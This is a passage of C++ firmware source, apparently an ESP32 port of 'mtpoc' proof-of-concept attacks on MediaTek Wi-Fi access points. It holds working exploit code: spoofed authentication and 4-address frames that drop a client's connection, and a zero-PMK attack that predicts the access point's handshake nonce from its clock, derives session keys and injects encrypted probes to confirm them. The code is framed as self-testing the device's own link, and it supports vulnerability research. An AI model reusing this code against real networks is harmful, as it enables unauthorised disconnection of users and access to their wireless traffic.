        if (g_victim.dropSeen || !WiFi.isConnected()) return true;
        if (check(EscPress)) {
            aborted = true;
            return false;
        }
        if (millis() >= nextPoke) {
            sendFrame(buildDataToAp(victimSta, g_targetBssid, ETYPE_EAPOL, pokeBody, sizeof(pokeBody), 0x30));
            nextPoke = millis() + 700;
        }
        vTaskDelay(pdMS_TO_TICKS(10));
    }
    return g_victim.dropSeen || !WiFi.isConnected();
}

void showSelfTestReport(const String &title, const String &body) {
    saveTextReport(title, body);
    ScrollableTextArea area(title);
    area.fromString(body);
    area.show();
}

void runAuthRemovalTest(const TargetInfo &target) {
    drawMainBorderWithTitle("MTPoC Auth Removal");
    padprintln("Victim: this device's own link");
    padprintln("SSID: " + target.ssid);
    padprintln("ESC aborts");
    Serial.println("[mtpoc] auth-removal self-test: starting (PoC 07)");

    if (!WiFi.isConnected()) {
        displayError("Connect to Wi-Fi first", true);
        return;
    }
    WiFi.macAddress(g_victimMac);
    std::vector<uint8_t> victim(g_victimMac, g_victimMac + 6);

    if (!startConnectedRadio()) {
        displayError("Promiscuous start failed", true);
        return;
    }

    bool aborted = false;
    // PoC 07, --alg 1: one Shared-Key Authentication frame with SA = victim.
    sendFrame(buildAuth(victim, 1));
    bool dropped = watchVictimDrop(victim, 6000, aborted);
    stopConnectedRadio();

    bool linkDown = !WiFi.isConnected();
    String verdict;
    if (aborted) verdict = "INCOMPLETE: aborted by user";
    else if (g_victim.dropSeen)
        verdict = "AFFECTED: AP answered victim frames with " + dropKind(g_victim.dropSubtype) +
                  " reason=" + String(g_victim.dropReason);
    else if (linkDown) verdict = "AFFECTED: own link dropped after spoofed auth";
    else verdict = "NOT REPRODUCED: no deauth/disassoc towards victim";
    Serial.println("[mtpoc] AUTH-REMOVAL VERDICT: " + verdict);

    String report = "Auth-frame removal (PoC 07)\n\n";
    report += "Victim (self): " + macToString(g_victimMac) + "\n";
    report += "Frame: 1x Shared-Key auth, SA=victim\n";
    report += "AP->victim drop seen: " + String(g_victim.dropSeen ? "yes" : "no");
    if (g_victim.dropSeen) report += " (" + dropKind(g_victim.dropSubtype) + " reason " + String(g_victim.dropReason) + ")";
    report += "\nOwn link lost: " + String(linkDown ? "yes" : "no") + "\n\n";
    report += verdict + "\n";
    if (linkDown) report += "\nReconnect needed to run more tests.\n";
    showSelfTestReport("MTPoC removal", report);
}

void runFourAddrRemovalTest(const TargetInfo &target) {
    drawMainBorderWithTitle("MTPoC 4Addr Removal");
    padprintln("Victim: this device's own link");
    padprintln("SSID: " + target.ssid);
    padprintln("ESC aborts");
    Serial.println("[mtpoc] 4addr-removal self-test: starting (PoC 08)");

    if (!WiFi.isConnected()) {
        displayError("Connect to Wi-Fi first", true);
        return;
    }
    WiFi.macAddress(g_victimMac);
    std::vector<uint8_t> victim(g_victimMac, g_victimMac + 6);
    std::vector<uint8_t> sender = staAddress(DATA_STA_INDEX);

    if (!startConnectedRadio()) {
        displayError("Promiscuous start failed", true);
        return;
    }

    DataTestResult assoc;
    bool aborted = !assocViaBypass(target, assoc);

    if (assoc.associated) {
        g_victim.dropSeen = false;
        g_victim.dropReason = 0xffff;
        sendFrame(buildFourAddrFrame(sender, victim.data()));
        Serial.println("[mtpoc] 4addr: injected, watching victim");
        watchVictimDrop(victim, 6000, aborted);
        sendFrame(buildDeauth(sender, 9));
    } else {
        Serial.println("[mtpoc] 4addr: bypass assoc refused, frame not sent");
    }
    stopConnectedRadio();

    bool linkDown = !WiFi.isConnected();
    String verdict;
    if (aborted) verdict = "INCOMPLETE: aborted by user";
    else if (!assoc.associated) verdict = "INCONCLUSIVE: bypass association refused";
    else if (g_victim.dropSeen)
        verdict = "AFFECTED: AP answered victim frames with " + dropKind(g_victim.dropSubtype) +
                  " reason=" + String(g_victim.dropReason);
    else if (linkDown) verdict = "AFFECTED: own link dropped after 4-address frame";
    else verdict = "NOT REPRODUCED: keyless 4-address sender rejected/ignored";
    Serial.println("[mtpoc] 4ADDR-REMOVAL VERDICT: " + verdict);

    String report = "4-addr removal (PoC 08)\n\n";
    report += "Victim (self): " + macToString(g_victimMac) + "\n";
    report += "Sender STA: " + macToString(sender.data()) + " assoc=" + (assoc.associated ? "ok" : "refused") + "\n";
    report += "AP->victim drop seen: " + String(g_victim.dropSeen ? "yes" : "no") + "\n";
    report += "Own link lost: " + String(linkDown ? "yes" : "no") + "\n\n";
    report += verdict + "\n";
    if (linkDown) report += "\nReconnect needed to run more tests.\n";
    showSelfTestReport("MTPoC removal", report);
}

// ================= PoC 02: zero-PMK session via the WPS residue record ==========
//
// MediaTek hostapd leaves a phantom association record (AA = SPA = all-zero,
// PMK = 32 zero bytes) when an association advertising both PSK and SAE with
// capabilities 0 is refused, then a {SAE, PMF-required} + WPS-IE association is
// accepted. The AP runs a 4-way handshake for that record without transmitting
// message 1, so the ANonce must be predicted: it is GenRandom(MAC, jiffies),
// a 32-round PRF-SHA1 chain. Success is proven by a CCMP-encrypted ARP reply
// whose MIC verifies under the candidate PTK. Port of mtpoc PoC 02, --wpa2 form.
// All traffic goes through one locally administered test station only.

// ---- software SHA-1 (fast for small messages; no hw peripheral contention) ----

inline uint32_t rol32(uint32_t v, int n) { return (v << n) | (v >> (32 - n)); }
inline uint32_t ror32(uint32_t v, int n) { return (v >> n) | (v << (32 - n)); }

struct Sha1Ctx {
    uint32_t h[5];
    uint64_t total;
    uint8_t buf[64];
    size_t bufLen;
};

void sha1Block(uint32_t h[5], const uint8_t *p) {
    uint32_t w[80];
    for (int i = 0; i < 16; i++)
        w[i] = ((uint32_t)p[i * 4] << 24) | ((uint32_t)p[i * 4 + 1] << 16) | ((uint32_t)p[i * 4 + 2] << 8) |
               p[i * 4 + 3];
    for (int i = 16; i < 80; i++) w[i] = rol32(w[i - 3] ^ w[i - 8] ^ w[i - 14] ^ w[i - 16], 1);
    uint32_t a = h[0], b = h[1], c = h[2], d = h[3], e = h[4];
    for (int i = 0; i < 80; i++) {
        uint32_t f, k;
        if (i < 20) { f = (b & c) | (~b & d); k = 0x5A827999; }
        else if (i < 40) { f = b ^ c ^ d; k = 0x6ED9EBA1; }
        else if (i < 60) { f = (b & c) | (b & d) | (c & d); k = 0x8F1BBCDC; }
        else { f = b ^ c ^ d; k = 0xCA62C1D6; }
        uint32_t t = rol32(a, 5) + f + e + k + w[i];
        e = d; d = c; c = rol32(b, 30); b = a; a = t;
    }
    h[0] += a; h[1] += b; h[2] += c; h[3] += d; h[4] += e;
}

void sha1FromState(Sha1Ctx &c, const uint32_t state[5], uint64_t total) {
    memcpy(c.h, state, sizeof(c.h));
    c.total = total;
    c.bufLen = 0;
}

void sha1Init(Sha1Ctx &c) {
    static const uint32_t iv[5] = {0x67452301, 0xEFCDAB89, 0x98BADCFE, 0x10325476, 0xC3D2E1F0};
    sha1FromState(c, iv, 0);
}

void sha1Update(Sha1Ctx &c, const void *data, size_t len) {
    const uint8_t *p = (const uint8_t *)data;
    c.total += len;
    while (len) {
        size_t take = 64 - c.bufLen;
        if (take > len) take = len;
        memcpy(c.buf + c.bufLen, p, take);
        c.bufLen += take; p += take; len -= take;
        if (c.bufLen == 64) { sha1Block(c.h, c.buf); c.bufLen = 0; }
    }
}

void sha1Final(Sha1Ctx &c, uint8_t out[20]) {
    uint64_t bits = c.total * 8;
    uint8_t pad = 0x80;
    sha1Update(c, &pad, 1);
    pad = 0;
    while (c.bufLen != 56) sha1Update(c, &pad, 1);
    uint8_t lenb[8];
    for (int i = 0; i < 8; i++) lenb[7 - i] = (bits >> (8 * i)) & 0xff;
    sha1Update(c, lenb, 8);
    for (int i = 0; i < 5; i++) {
        out[i * 4] = (c.h[i] >> 24) & 0xff;
        out[i * 4 + 1] = (c.h[i] >> 16) & 0xff;
        out[i * 4 + 2] = (c.h[i] >> 8) & 0xff;
        out[i * 4 + 3] = c.h[i] & 0xff;
    }
}

// ---- software SHA-256 ----

struct Sha256Ctx {
    uint32_t h[8];
    uint64_t total;
    uint8_t buf[64];
    size_t bufLen;
};

const uint32_t SHA256_K[64] = {
    0x428a2f98, 0x71374491, 0xb5c0fbcf, 0xe9b5dba5, 0x3956c25b, 0x59f111f1, 0x923f82a4, 0xab1c5ed5,
    0xd807aa98, 0x12835b01, 0x243185be, 0x550c7dc3, 0x72be5d74, 0x80deb1fe, 0x9bdc06a7, 0xc19bf174,
    0xe49b69c1, 0xefbe4786, 0x0fc19dc6, 0x240ca1cc, 0x2de92c6f, 0x4a7484aa, 0x5cb0a9dc, 0x76f988da,
    0x983e5152, 0xa831c66d, 0xb00327c8, 0xbf597fc7, 0xc6e00bf3, 0xd5a79147, 0x06ca6351, 0x14292967,
    0x27b70a85, 0x2e1b2138, 0x4d2c6dfc, 0x53380d13, 0x650a7354, 0x766a0abb, 0x81c2c92e, 0x92722c85,
    0xa2bfe8a1, 0xa81a664b, 0xc24b8b70, 0xc76c51a3, 0xd192e819, 0xd6990624, 0xf40e3585, 0x106aa070,
    0x19a4c116, 0x1e376c08, 0x2748774c, 0x34b0bcb5, 0x391c0cb3, 0x4ed8aa4a, 0x5b9cca4f, 0x682e6ff3,
    0x748f82ee, 0x78a5636f, 0x84c87814, 0x8cc70208, 0x90befffa, 0xa4506ceb, 0xbef9a3f7, 0xc67178f2,
};

void sha256Block(uint32_t h[8], const uint8_t *p) {
    uint32_t w[64];
    for (int i = 0; i < 16; i++)
        w[i] = ((uint32_t)p[i * 4] << 24) | ((uint32_t)p[i * 4 + 1] << 16) | ((uint32_t)p[i * 4 + 2] << 8) |
               p[i * 4 + 3];
    for (int i = 16; i < 64; i++) {
        uint32_t s0 = ror32(w[i - 15], 7) ^ ror32(w[i - 15], 18) ^ (w[i - 15] >> 3);
        uint32_t s1 = ror32(w[i - 2], 17) ^ ror32(w[i - 2], 19) ^ (w[i - 2] >> 10);
        w[i] = w[i - 16] + s0 + w[i - 7] + s1;
    }
    uint32_t a = h[0], b = h[1], c = h[2], d = h[3], e = h[4], f = h[5], g = h[6], hh = h[7];
    for (int i = 0; i < 64; i++) {
        uint32_t s1 = ror32(e, 6) ^ ror32(e, 11) ^ ror32(e, 25);
        uint32_t ch = (e & f) ^ (~e & g);
        uint32_t t1 = hh + s1 + ch + SHA256_K[i] + w[i];
        uint32_t s0 = ror32(a, 2) ^ ror32(a, 13) ^ ror32(a, 22);
        uint32_t mj = (a & b) ^ (a & c) ^ (b & c);
        uint32_t t2 = s0 + mj;
        hh = g; g = f; f = e; e = d + t1; d = c; c = b; b = a; a = t1 + t2;
    }
    h[0] += a; h[1] += b; h[2] += c; h[3] += d; h[4] += e; h[5] += f; h[6] += g; h[7] += hh;
}

void sha256Init(Sha256Ctx &c) {
    static const uint32_t iv[8] = {0x6a09e667, 0xbb67ae85, 0x3c6ef372, 0xa54ff53a,
                                   0x510e527f, 0x9b05688c, 0x1f83d9ab, 0x5be0cd19};
    memcpy(c.h, iv, sizeof(c.h));
    c.total = 0;
    c.bufLen = 0;
}

void sha256Update(Sha256Ctx &c, const void *data, size_t len) {
    const uint8_t *p = (const uint8_t *)data;
    c.total += len;
    while (len) {
        size_t take = 64 - c.bufLen;
        if (take > len) take = len;
        memcpy(c.buf + c.bufLen, p, take);
        c.bufLen += take; p += take; len -= take;
        if (c.bufLen == 64) { sha256Block(c.h, c.buf); c.bufLen = 0; }
    }
}

void sha256Final(Sha256Ctx &c, uint8_t out[32]) {
    uint64_t bits = c.total * 8;
    uint8_t pad = 0x80;
    sha256Update(c, &pad, 1);
    pad = 0;
    while (c.bufLen != 56) sha256Update(c, &pad, 1);
    uint8_t lenb[8];
    for (int i = 0; i < 8; i++) lenb[7 - i] = (bits >> (8 * i)) & 0xff;
    sha256Update(c, lenb, 8);
    for (int i = 0; i < 8; i++) {
        out[i * 4] = (c.h[i] >> 24) & 0xff;
        out[i * 4 + 1] = (c.h[i] >> 16) & 0xff;
        out[i * 4 + 2] = (c.h[i] >> 8) & 0xff;
        out[i * 4 + 3] = c.h[i] & 0xff;
    }
}

void hmacSha256(const uint8_t *key, size_t keyLen, const uint8_t *msg, size_t msgLen, uint8_t out[32]) {
    uint8_t k[64] = {};
    if (keyLen > 64) {
        Sha256Ctx c; sha256Init(c); sha256Update(c, key, keyLen); sha256Final(c, k);
    } else {
        memcpy(k, key, keyLen);
    }
    uint8_t pad[64];
    Sha256Ctx c;
    for (int i = 0; i < 64; i++) pad[i] = k[i] ^ 0x36;
    sha256Init(c); sha256Update(c, pad, 64); sha256Update(c, msg, msgLen);
    uint8_t inner[32]; sha256Final(c, inner);
    for (int i = 0; i < 64; i++) pad[i] = k[i] ^ 0x5c;
    sha256Init(c); sha256Update(c, pad, 64); sha256Update(c, inner, 32);
    sha256Final(c, out);
}

// IEEE 802.11 KDF (HMAC-SHA256), used by AKM 8 (SAE) as on the vulnerable path.
void kdfSha256(const uint8_t *key, const char *label, const uint8_t *ctx, size_t ctxLen, int bits, uint8_t *out) {
    int outLen = bits / 8;
    uint8_t msg[64];
    size_t labelLen = strlen(label);
    for (uint16_t i = 1; outLen > 0; i++) {
        size_t pos = 0;
        msg[pos++] = i & 0xff; msg[pos++] = i >> 8;                 // <H i
        memcpy(msg + pos, label, labelLen); pos += labelLen;
        memcpy(msg + pos, ctx, ctxLen); pos += ctxLen;
        msg[pos++] = bits & 0xff; msg[pos++] = (bits >> 8) & 0xff;  // <H bits
        uint8_t digest[32];
        hmacSha256(key, 32, msg, pos, digest);
        int take = outLen < 32 ? outLen : 32;
        memcpy(out, digest, take);
        out += take; outLen -= take;
    }
}

// PTK for AKM 8: KCK = [0:16], KEK = [16:32], TK = [32:48].
void ptkSha256(const uint8_t pmk[32], const uint8_t aa[6], const uint8_t spa[6],
               const uint8_t anonce[32], const uint8_t snonce[32], uint8_t ptk[48]) {
    uint8_t data[76];
    memcpy(data, memcmp(aa, spa, 6) < 0 ? aa : spa, 6);
    memcpy(data + 6, memcmp(aa, spa, 6) < 0 ? spa : aa, 6);
    memcpy(data + 12, memcmp(anonce, snonce, 32) < 0 ? anonce : snonce, 32);
    memcpy(data + 44, memcmp(anonce, snonce, 32) < 0 ? snonce : anonce, 32);
    kdfSha256(pmk, "Pairwise key expansion", data, sizeof(data), 384, ptk);
}

// ---- MediaTek GenRandom: PRF-SHA1(0^32, "Init Counter", MAC || jiffies || prev || round) ----

uint32_t g_genIpad[5];
uint32_t g_genOpad[5];
bool g_genPadsReady = false;

void genPadsInit() {
    if (g_genPadsReady) return;
    uint8_t pad[64];
    Sha1Ctx c;
    memset(pad, 0x36, 64);
    sha1Init(c); sha1Update(c, pad, 64);
    memcpy(g_genIpad, c.h, sizeof(g_genIpad));
    memset(pad, 0x5c, 64);
    sha1Init(c); sha1Update(c, pad, 64);
    memcpy(g_genOpad, c.h, sizeof(g_genOpad));
    g_genPadsReady = true;
}

// SHA1 state after ipad + "Init Counter\0" + mac + le64(tick & mask)
void genInner(const uint8_t mac[6], uint64_t tick, int bits, Sha1Ctx &out) {
    sha1FromState(out, g_genIpad, 64);
    sha1Update(out, "Init Counter", 13); // trailing NUL included
    sha1Update(out, mac, 6);
    uint64_t t = bits == 64 ? tick : tick & 0xffffffffULL;
    uint8_t tb[8];
    for (int i = 0; i < 8; i++) tb[i] = (t >> (8 * i)) & 0xff;
    sha1Update(out, tb, 8);
}

// One PRF-SHA1 round -> 32 bytes of chain material.
void genRound(const Sha1Ctx &inner, const uint8_t prev[32], int roundNo, uint8_t out[32]) {
    for (int counter = 0; counter < 2; counter++) {
        Sha1Ctx h = inner;
        sha1Update(h, prev, 32);
        uint8_t suffix[3] = {(uint8_t)roundNo, (uint8_t)(roundNo >> 8), (uint8_t)counter};
        sha1Update(h, suffix, 3);
        uint8_t idig[20];
        sha1Final(h, idig);
        Sha1Ctx o;
        sha1FromState(o, g_genOpad, 64);
        sha1Update(o, idig, 20);
        uint8_t odig[20];
        sha1Final(o, odig);
        if (counter == 0) memcpy(out, odig, 20);
        else memcpy(out + 20, odig, 12);
    }
}

// GenRandom(mac, tick); slipRound >= 0 models a jiffies increment before that round.
void genRandom(const uint8_t mac[6], uint64_t tick, int bits, int slipRound, uint8_t out[32]) {
    genPadsInit();
    Sha1Ctx first, second;
    if (slipRound != 0) genInner(mac, tick, bits, first);
    if (slipRound >= 0) genInner(mac, tick + 1, bits, second);
    uint8_t res[32] = {}, prev[32];
    for (int r = 0; r < 32; r++) {
        const Sha1Ctx &use = (slipRound >= 0 && r >= slipRound) ? second : first;
        memcpy(prev, res, 32);
        genRound(use, prev, r, res);
    }
    memcpy(out, res, 32);
}

// gen_random_candidates(): all 33 outputs for a tick sharing the all-tick prefix
// (560 rounds instead of 33 * 32). out[0] = no-slip, out[s + 1] = slip round s.
void genRandomCandidates(const uint8_t mac[6], uint64_t tick, int bits, uint8_t out[33][32]) {
    genPadsInit();
    Sha1Ctx first, second;
    genInner(mac, tick, bits, first);
    uint8_t prefix[33][32] = {};
    for (int r = 0; r < 32; r++) genRound(first, prefix[r], r, prefix[r + 1]);
    memcpy(out[0], prefix[32], 32);
    genInner(mac, tick + 1, bits, second);
    for (int slip = 0; slip < 32; slip++) {
        uint8_t res[32], prev[32];
        memcpy(res, prefix[slip], 32);
        for (int r = slip; r < 32; r++) {
            memcpy(prev, res, 32);
            genRound(second, prev, r, res);
        }
        memcpy(out[slip + 1], res, 32);
    }
}

// ---- AES-128 (mbedTLS), AES-CMAC and AES-CCM ----

void dbl128(uint8_t b[16]) {
    uint8_t carry = 0;
    for (int i = 15; i >= 0; i--) {
        uint8_t nc = b[i] >> 7;
        b[i] = (b[i] << 1) | carry;
        carry = nc;
    }
    if (carry) b[15] ^= 0x87;
}

void aesCmac(const uint8_t key[16], const uint8_t *msg, size_t len, uint8_t out[16]) {
    mbedtls_aes_context ctx;
    mbedtls_aes_init(&ctx);
    mbedtls_aes_setkey_enc(&ctx, key, 128);
    uint8_t L[16] = {};
    mbedtls_aes_crypt_ecb(&ctx, MBEDTLS_AES_ENCRYPT, L, L);
    uint8_t k1[16], k2[16];
    memcpy(k1, L, 16); dbl128(k1);
    memcpy(k2, k1, 16); dbl128(k2);
    size_t n = len ? (len + 15) / 16 : 1;
    uint8_t last[16];
    if (len && len % 16 == 0) {
        for (int i = 0; i < 16; i++) last[i] = msg[len - 16 + i] ^ k1[i];
    } else {
        size_t rem = len - (n - 1) * 16;
        memset(last, 0, 16);
        memcpy(last, msg + (n - 1) * 16, rem);
        last[rem] = 0x80;
        for (int i = 0; i < 16; i++) last[i] ^= k2[i];
    }
    uint8_t x[16] = {};
    for (size_t i = 0; i + 1 < n; i++) {
        uint8_t blk[16];
        for (int j = 0; j < 16; j++) blk[j] = x[j] ^ msg[i * 16 + j];
        mbedtls_aes_crypt_ecb(&ctx, MBEDTLS_AES_ENCRYPT, blk, x);
    }
    uint8_t blk[16];
    for (int j = 0; j < 16; j++) blk[j] = x[j] ^ last[j];
    mbedtls_aes_crypt_ecb(&ctx, MBEDTLS_AES_ENCRYPT, blk, out);
    mbedtls_aes_free(&ctx);
}

// AES-CCM with a 13-byte nonce and 8-byte tag (802.11 CCMP-128 parameters).
void ccmCore(const uint8_t key[16], const uint8_t nonce[13], const uint8_t *aad, size_t aadLen,
             const uint8_t *in, uint8_t *out, size_t len, uint8_t tag[8], bool decrypt) {
    mbedtls_aes_context ctx;
    mbedtls_aes_init(&ctx);
    mbedtls_aes_setkey_enc(&ctx, key, 128);

    uint8_t b0[16] = {};
    b0[0] = (aadLen ? 0x40 : 0) | ((8 - 2) / 2 << 3) | 1;
    memcpy(b0 + 1, nonce, 13);
    b0[14] = (len >> 8) & 0xff;
    b0[15] = len & 0xff;
    mbedtls_aes_crypt_ecb(&ctx, MBEDTLS_AES_ENCRYPT, b0, b0); // x = E(b0)

    auto macBlock = [&](const uint8_t blk[16]) {
        uint8_t tmp[16];
        for (int i = 0; i < 16; i++) tmp[i] = b0[i] ^ blk[i];
        mbedtls_aes_crypt_ecb(&ctx, MBEDTLS_AES_ENCRYPT, tmp, b0);
    };
    if (aadLen) {
        uint8_t blk[16] = {};
        blk[0] = (aadLen >> 8) & 0xff; blk[1] = aadLen & 0xff; // aadLen < 0xff00 always
        size_t copied = aadLen < 14 ? aadLen : 14;
        memcpy(blk + 2, aad, copied);
        macBlock(blk);
        size_t off = copied;
        while (off < aadLen) {
            memset(blk, 0, 16);
            size_t take = aadLen - off < 16 ? aadLen - off : 16;
            memcpy(blk, aad + off, take);
            macBlock(blk);
            off += take;
        }
        if ((aadLen + 2) % 16) { /* trailing partial block already MACed above */ }
    }
    for (size_t off = 0; off < len; off += 16) {
        uint8_t blk[16] = {};
        size_t take = len - off < 16 ? len - off : 16;
        const uint8_t *src = decrypt ? out + off : in + off; // MAC over plaintext
        if (decrypt) {
            // decrypt this block first
            uint8_t ctr[16] = {};
            ctr[0] = 1;
            memcpy(ctr + 1, nonce, 13);
            uint16_t c = (off / 16) + 1;
            ctr[14] = (c >> 8) & 0xff; ctr[15] = c & 0xff;
            mbedtls_aes_crypt_ecb(&ctx, MBEDTLS_AES_ENCRYPT, ctr, ctr);
            for (size_t i = 0; i < take; i++) out[off + i] = in[off + i] ^ ctr[i];
        }
        memcpy(blk, src, take);
        macBlock(blk);
        if (!decrypt) {
            uint8_t ctr[16] = {};
            ctr[0] = 1;
            memcpy(ctr + 1, nonce, 13);
            uint16_t c = (off / 16) + 1;
            ctr[14] = (c >> 8) & 0xff; ctr[15] = c & 0xff;
            mbedtls_aes_crypt_ecb(&ctx, MBEDTLS_AES_ENCRYPT, ctr, ctr);
            for (size_t i = 0; i < take; i++) out[off + i] = in[off + i] ^ ctr[i];
        }
    }
    memcpy(tag, b0, 8);
    uint8_t s0[16] = {};
    s0[0] = 1;
    memcpy(s0 + 1, nonce, 13);
    mbedtls_aes_crypt_ecb(&ctx, MBEDTLS_AES_ENCRYPT, s0, s0);
    for (int i = 0; i < 8; i++) tag[i] ^= s0[i];
    mbedtls_aes_free(&ctx);
}

// ---- 802.11 CCMP encapsulation ----

int frameHdrLen(const uint8_t *f) {
    bool a4 = (f[1] & 0x03) == 0x03;
    bool qos = f[0] & 0x80;
    int hlen = 24 + (a4 ? 6 : 0) + (qos ? 2 : 0);
    if (f[1] & 0x80) hlen += 4; // HT Control
    return hlen;
}

std::vector<uint8_t> ccmpAad(const uint8_t *f, int hlen) {
    bool a4 = (f[1] & 0x03) == 0x03;
    bool qos = f[0] & 0x80;
    std::vector<uint8_t> aad(22 + (a4 ? 6 : 0) + (qos ? 2 : 0), 0);
    aad[0] = qos ? f[0] & 0x8f : f[0];
    aad[1] = (f[1] & 0xc7) | 0x40;
    memcpy(aad.data() + 2, f + 4, 18);
    aad[20] = f[22] & 0x0f;
    aad[21] = 0;
    size_t off = 22;
    if (a4) { memcpy(aad.data() + off, f + 24, 6); off += 6; }
    if (qos) { aad[off] = f[a4 ? 30 : 24] & 0x0f; }
    return aad;
}

void ccmpNonce(const uint8_t *f, uint64_t pn, uint8_t nonce[13]) {
    bool a4 = (f[1] & 0x03) == 0x03;
    bool qos = f[0] & 0x80;
    nonce[0] = qos ? f[a4 ? 30 : 24] & 0x0f : 0;
    memcpy(nonce + 1, f + 10, 6); // A2
    for (int i = 0; i < 6; i++) nonce[7 + i] = (pn >> (8 * (5 - i))) & 0xff;
}

// CCMP-encrypt a payload for the given 802.11 header (header must have the
// Protected bit set). Returns ccmp_header || ciphertext || tag.
std::vector<uint8_t> ccmpEncrypt(const uint8_t tk[16], const std::vector<uint8_t> &header,
                                 const uint8_t *plain, size_t plainLen, uint64_t pn) {
    std::vector<uint8_t> out;
    out.reserve(8 + plainLen + 8);
    uint8_t ch[8] = {(uint8_t)pn, (uint8_t)(pn >> 8), 0, 0x20,
                     (uint8_t)(pn >> 16), (uint8_t)(pn >> 24), (uint8_t)(pn >> 32), (uint8_t)(pn >> 40)};
    appendBytes(out, ch, 8);
    uint8_t nonce[13];
    ccmpNonce(header.data(), pn, nonce);
    std::vector<uint8_t> aad = ccmpAad(header.data(), header.size());
    std::vector<uint8_t> ct(plainLen);
    uint8_t tag[8];
    ccmCore(tk, nonce, aad.data(), aad.size(), plain, ct.data(), plainLen, tag, false);
    appendBytes(out, ct.data(), ct.size());
    appendBytes(out, tag, 8);
    return out;
}

// Decrypt a protected data frame; plaintext returned via out, false on MIC fail.
bool ccmpDecrypt(const uint8_t tk[16], const uint8_t *f, uint16_t len, std::vector<uint8_t> &out) {
    if (len < 24 || (f[0] & 0x0c) != 0x08 || !(f[1] & 0x40)) return false;
    int hlen = frameHdrLen(f);
    if (len < hlen + 16) return false;
    const uint8_t *ch = f + hlen;
    if (!(ch[3] & 0x20)) return false;
    uint64_t pn = (uint64_t)ch[0] | ((uint64_t)ch[1] << 8) | ((uint64_t)ch[4] << 16) |
                  ((uint64_t)ch[5] << 24) | ((uint64_t)ch[6] << 32) | ((uint64_t)ch[7] << 40);
    uint8_t nonce[13];
    ccmpNonce(f, pn, nonce);
    std::vector<uint8_t> aad = ccmpAad(f, hlen);
    size_t ctLen = len - hlen - 8 - 8;
    out.assign(ctLen, 0);
    uint8_t tag[8];
    ccmCore(tk, nonce, aad.data(), aad.size(), ch + 8, out.data(), ctLen, tag, true);
    return memcmp(tag, f + len - 8, 8) == 0;
}

// ---- zero-PMK frame builders ----

// RSN element: group CCMP, pairwise CCMP, given AKM suite list, RSN capabilities.
std::vector<uint8_t> buildRsn(const uint8_t *akms, size_t akmCount, uint16_t caps) {
    std::vector<uint8_t> body = {0x01, 0x00, 0x00, 0x0f, 0xac, 0x04, 0x01, 0x00, 0x00, 0x0f, 0xac, 0x04};
    appendLe16(body, (uint16_t)akmCount);
    for (size_t i = 0; i < akmCount; i++) {
        uint8_t suite[4] = {0x00, 0x0f, 0xac, akms[i]};
        appendBytes(body, suite, 4);
    }
    appendLe16(body, caps);
    std::vector<uint8_t> el = {0x30, (uint8_t)body.size()};
    appendBytes(el, body.data(), body.size());
    return el;
}

// Association request exactly as mtpoc builds it: capability, listen, SSID,
// RATES, then the caller's element blob (no implicit TAIL).
std::vector<uint8_t> buildAssocIe(const std::vector<uint8_t> &sta, const String &ssid,
                                  const std::vector<uint8_t> &ies) {
    std::vector<uint8_t> frame = mgmtHeader(0x0000, sta, 2);
    appendLe16(frame, 0x1431);
    appendLe16(frame, 10);
    frame.push_back(0);
    frame.push_back((uint8_t)ssid.length());
    appendBytes(frame, reinterpret_cast<const uint8_t *>(ssid.c_str()), ssid.length());
    appendBytes(frame, RATES, sizeof(RATES));
    appendBytes(frame, ies.data(), ies.size());
    return frame;
}

void appendBe64(std::vector<uint8_t> &f, uint64_t v) {
    for (int i = 0; i < 8; i++) f.push_back((v >> (8 * (7 - i))) & 0xff);
}

// EAPOL-Key frame (full EAPOL PDU) like mtpoc eapol_key(): ver=1 type=3,
// descriptor 2, MIC field zeroed for later patching at offset 81.
std::vector<uint8_t> buildEapolKey(uint16_t info, uint64_t replay, const uint8_t nonce[32],
                                   const std::vector<uint8_t> &keyData) {
    std::vector<uint8_t> body;
    body.push_back(2);                    // key descriptor type (RSN)
    appendBe16(body, info);
    appendBe16(body, 0);                  // key length
    appendBe64(body, replay);
    appendBytes(body, nonce, 32);
    body.resize(body.size() + 16, 0);     // key IV
    body.resize(body.size() + 8, 0);      // key RSC
    body.resize(body.size() + 8, 0);      // key ID
    body.resize(body.size() + 16, 0);     // MIC (zeroed)
    appendBe16(body, (uint16_t)keyData.size());
    appendBytes(body, keyData.data(), keyData.size());
    std::vector<uint8_t> eapol = {1, 3};
    appendBe16(eapol, (uint16_t)body.size());
    appendBytes(eapol, body.data(), body.size());
    return eapol;
}

void setEapolMic(std::vector<uint8_t> &eapol, const uint8_t mic[16]) {
    if (eapol.size() >= 97) memcpy(eapol.data() + 81, mic, 16);
}

// CCMP-encrypted broadcast ARP request from the candidate's pairwise key.
std::vector<uint8_t> buildCcmpArpProbe(const uint8_t *sta, const uint8_t tk[16],
                                       const IPAddress &senderIp, const IPAddress &targetIp,
                                       uint16_t seq, uint64_t pn) {
    std::vector<uint8_t> plain;
    appendBytes(plain, LLC_SNAP, sizeof(LLC_SNAP));
    appendBe16(plain, ETYPE_ARP);
    const uint8_t arpHead[8] = {0x00, 0x01, 0x08, 0x00, 0x06, 0x04, 0x00, 0x01};
    appendBytes(plain, arpHead, 8);
    appendBytes(plain, sta, 6);
    for (int i = 0; i < 4; i++) plain.push_back(senderIp[i]);
    appendBytes(plain, (const uint8_t *)"\0\0\0\0\0\0", 6);
    for (int i = 0; i < 4; i++) plain.push_back(targetIp[i]);

    std::vector<uint8_t> header;
    appendLe16(header, 0x4108); // data, ToDS + Protected
    appendLe16(header, 0);
    appendBytes(header, g_targetBssid, 6);
    appendBytes(header, sta, 6);
    appendBytes(header, (const uint8_t *)"\xff\xff\xff\xff\xff\xff", 6);
    appendLe16(header, (seq & 0x0fff) << 4);
    std::vector<uint8_t> frame = header;
    std::vector<uint8_t> enc = ccmpEncrypt(tk, header, plain.data(), plain.size(), pn);
    appendBytes(frame, enc.data(), enc.size());
    return frame;
}

bool validArpReply(const std::vector<uint8_t> &plain, const IPAddress &senderIp,
                   const IPAddress &targetIp) {
    if (plain.size() < 36) return false;
    if (memcmp(plain.data(), LLC_SNAP, 6) != 0 || plain[6] != 0x08 || plain[7] != 0x06) return false;
    const uint8_t *arp = plain.data() + 8;
    if (memcmp(arp, "\x00\x01\x08\x00", 4) != 0 || arp[6] != 0 || arp[7] != 2) return false;
    for (int i = 0; i < 4; i++) {
        if (arp[14 + i] != targetIp[i]) return false;
        if (arp[24 + i] != senderIp[i]) return false;
    }
    return true;
}

// ---- zero-PMK clock recovery ----

constexpr double JIFFIES_HZ = 250.0;
constexpr uint64_t INITIAL_JIFFIES = 0xfffedb08ULL;
